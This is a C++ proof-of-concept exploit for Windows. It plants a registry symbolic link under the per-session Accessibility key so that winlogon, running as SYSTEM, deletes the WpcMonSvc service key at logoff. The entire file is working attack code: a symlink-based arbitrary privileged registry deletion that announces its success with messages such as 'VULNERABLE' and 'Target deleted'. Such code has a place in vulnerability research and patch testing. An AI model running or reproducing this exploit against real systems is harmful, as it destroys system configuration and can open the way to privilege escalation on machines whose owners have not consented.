#include <iostream>
#include <stdio.h>
#include <windows.h>
#include <string>
#include <string.h>
#include <sddl.h>
#include <strsafe.h>
#include <Aclapi.h>
#include <wtsapi32.h>

#pragma warning(disable:4996)
#pragma comment(lib, "ntdll")
#pragma comment(lib, "wtsapi32.lib")

using namespace std;

extern "C" int NTAPI NtDeleteKey(HKEY);

#define TARGET_KEY L"SYSTEM\\CurrentControlSet\\Services\\WpcMonSvc"


DWORD GetCurrentSessionId() {
	DWORD sessionId = 0;
	ProcessIdToSessionId(GetCurrentProcessId(), &sessionId);
	return sessionId;
}

VOID deletekey(WCHAR* str) {
	HKEY Handle = NULL;
	ULONG ret = NULL;
	HKEY hKey2 = NULL;
	HKEY hKey3 = NULL;

	DWORD sessionId = GetCurrentSessionId();
	WCHAR sessionKey[MAX_PATH]{};
	StringCchPrintfW(sessionKey, MAX_PATH,
		L"Software\\Microsoft\\Windows NT\\CurrentVersion\\Accessibility\\Session%u", sessionId);

	WCHAR childPath[MAX_PATH]{};
	StringCchPrintfW(childPath, MAX_PATH, L"%s\\PoCLink", sessionKey);

	WCHAR nativePath[MAX_PATH]{};
	wcscat(nativePath, L"\\REGISTRY\\MACHINE\\");
	wcscat(nativePath, str);

	// Open session key with KEY_CREATE_LINK | KEY_CREATE_SUB_KEY
	HKEY hSession = NULL;
	ret = RegOpenKeyExW(HKEY_LOCAL_MACHINE, sessionKey, 0,
		KEY_CREATE_LINK | KEY_CREATE_SUB_KEY, &hSession);
	if (ret != ERROR_SUCCESS) {
		printf("[-] Session key not found or patched (KEY_CREATE_LINK removed)\n");
		printf("[-] Try Win+U first to create session key\n");
		return;
	}
	printf("[+] Session key has KEY_CREATE_LINK - VULNERABLE\n");

	// Clean up existing symlink
	ret = RegOpenKeyExW(HKEY_LOCAL_MACHINE, childPath,
		REG_OPTION_OPEN_LINK, DELETE, &hKey2);
	if (hKey2) {
		ret = NtDeleteKey(hKey2);
		if (ret == ERROR_SUCCESS) {
			printf("[+] The existing symbolic link has been deleted\n");
		}
	}

	// Create symbolic link under session key handle
	ret = RegCreateKeyExW(hSession, L"PoCLink", 0, nullptr,
		REG_OPTION_CREATE_LINK | REG_OPTION_VOLATILE, KEY_SET_VALUE, nullptr, &Handle, nullptr);
	RegCloseKey(hSession);
	if (ret == ERROR_SUCCESS) {
		printf("[+] RegCreateKeyExW symlink ok\n");
	}
	else {
		printf("[-] RegCreateKeyExW symlink Error  %d\n", ret);
		exit(-1);
	}

	// Link to path
	RegSetValueExW(Handle, L"SymbolicLinkValue", 0, REG_LINK, (const BYTE*)nativePath,
		wcslen(nativePath) * sizeof(WCHAR));

	printf("[+] Symlink planted, log off to trigger RegDeleteTreeW\n");

	// After logoff/reboot, verify target is deleted
	// winlogon (SYSTEM) -> WlAccessibilityOnShutdown -> RegDeleteTreeW(HKLM, SessionPath)
	Sleep(2000);

	ret = RegOpenKeyExW(HKEY_LOCAL_MACHINE, str, NULL, MAXIMUM_ALLOWED, &hKey3);
	if (ret == ERROR_FILE_NOT_FOUND) {
		printf("[+] Target deleted\n");
		CloseHandle(hKey3);
	}
}

int main() {
	DWORD sessionId = GetCurrentSessionId();
	printf("[*] Session ID: %u\n", sessionId);

	WCHAR* target = (WCHAR*)TARGET_KEY;

	deletekey(target);

	return 0;
}
